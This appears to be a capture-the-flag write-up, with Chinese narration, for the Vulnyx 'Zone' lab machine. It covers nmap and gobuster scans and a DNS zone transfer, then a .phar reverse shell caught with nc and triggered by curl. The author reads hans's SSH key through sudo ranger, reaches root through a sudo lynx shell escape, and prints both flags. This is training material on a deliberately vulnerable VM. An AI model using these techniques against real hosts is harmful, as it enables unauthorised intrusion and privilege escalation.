---
date: 2024-11-16T20:20:46+08:00
title : 'Vulnyx-Zone'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,53,80 192.168.0.185 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 f7:ea:48:1a:a3:46:0b:bd:ac:47:73:e8:78:25:af:42 (RSA)
|   256 2e:41:ca:86:1c:73:ca:de:ed:b8:74:af:d2:06:5c:68 (ECDSA)
|_  256 33:6e:a2:58:1c:5e:37:e1:98:8c:44:b1:1c:36:6d:75 (ED25519)
53/tcp open  domain  (unknown banner: not currently available)
| dns-nsid:
|_  bind.version: not currently available
| fingerprint-strings:
|   DNSVersionBindReqTCP:
|     version
|     bind
|_    currently available
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.38 (Debian)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port53-TCP:V=7.94SVN%I=7%D=11/16%Time=67388E86%P=x86_64-pc-linux-gnu%r(
SF:DNSVersionBindReqTCP,52,"\0P\0\x06\x85\0\0\x01\0\x01\0\x01\0\0\x07versi
SF:on\x04bind\0\0\x10\0\x03\xc0\x0c\0\x10\0\x03\0\0\0\0\0\x18\x17not\x20cu
SF:rrently\x20available\xc0\x0c\0\x02\0\x03\0\0\0\0\0\x02\xc0\x0c");
MAC Address: 08:00:27:03:55:5D (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.0.185/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,html,txt
/index.html           (Status: 200) [Size: 10700]
/robots.txt           (Status: 200) [Size: 67]

$ cat robots.txt
User-agent: *
Allow: /

Sitemap: http://securezone.nyx/sitemap.xml

$ cat /etc/hosts
192.168.0.185   securezone.nyx

$ dig axfr securezone.nyx @192.168.0.185

; <<>> DiG 9.20.2-1-Debian <<>> axfr securezone.nyx @192.168.0.185
;; global options: +cmd
securezone.nyx.         604800  IN      SOA     ns1.securezone.nyx. root.securezone.nyx. 2 604800 86400 2419200 604800
securezone.nyx.         604800  IN      NS      ns1.securezone.nyx.
admin.securezone.nyx.   604800  IN      A       127.0.0.1
ns1.securezone.nyx.     604800  IN      A       127.0.0.1
upl0ads.securezone.nyx. 604800  IN      A       127.0.0.1
www.securezone.nyx.     604800  IN      A       127.0.0.1
securezone.nyx.         604800  IN      SOA     ns1.securezone.nyx. root.securezone.nyx. 2 604800 86400 2419200 604800
;; Query time: 0 msec
;; SERVER: 192.168.0.185#53(192.168.0.185) (TCP)
;; WHEN: Sat Nov 16 07:35:44 EST 2024
;; XFR size: 7 records (messages 1, bytes 248)

$ cat /etc/hosts
192.168.0.185   securezone.nyx
192.168.0.185   upl0ads.securezone.nyx
192.168.0.185   admin.securezone.nyx
```

打开burpsuite进入upl0ads.securezone.nyx，上传1.php（反弹shell）发现没有成功

```text
$ gobuster dir -u http://upl0ads.securezone.nyx/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt
/uploads              (Status: 301) [Size: 334] [--> http://upl0ads.securezone.nyx/uploads/]
/css                  (Status: 301) [Size: 330] [--> http://upl0ads.securezone.nyx/css/]

$ curl http://upl0ads.securezone.nyx/uploads/2.phar
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.231] from (UNKNOWN) [192.168.31.65] 35020
Linux MiWiFi-RD04-srv 4.19.0-24-amd64 #1 SMP Debian 4.19.282-1 (2023-04-29) x86_64 GNU/Linux
 13:32:49 up 5 min,  0 users,  load average: 0.10, 0.22, 0.10
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@MiWiFi-RD04-srv:/$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for www-data on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on MiWiFi-RD04-srv:
    (hans) NOPASSWD: /usr/bin/ranger

www-data@MiWiFi-RD04-srv:/$ sudo -u hans /usr/bin/ranger /home/hans/.ssh/
```

通过这个命令可以选择id_rsa来看到私钥的内容，在这里一定要把终端的交互性来提高一下，浏览文本的时候无法显示不全的时候，选中id_rsa进去看，可能高亮的地方不会移动，确保操作的准确性进行盲操。

```text
hans@MiWiFi-RD04-srv:~$ cat user.txt
da95d973ced23c4a38c47a5b4c7a8ab5

$ ssh -i id_rsa hans@192.168.31.65
Linux MiWiFi-RD04-srv 4.19.0-24-amd64 #1 SMP Debian 4.19.282-1 (2023-04-29) x86_64
hans@MiWiFi-RD04-srv:~$ id
uid=1000(hans) gid=1000(hans) grupos=1000(hans)

hans@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for hans on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User hans may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/lynx

hans@MiWiFi-RD04-srv:~$ sudo lynx
```

输入 !

```text
root@MiWiFi-RD04-srv:/home/hans# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
63b45f07f0c3a693f2acea8438f68fc1
```

原页链接（显示文字与地址不同）

```text
http://www.securezone.nyx
```
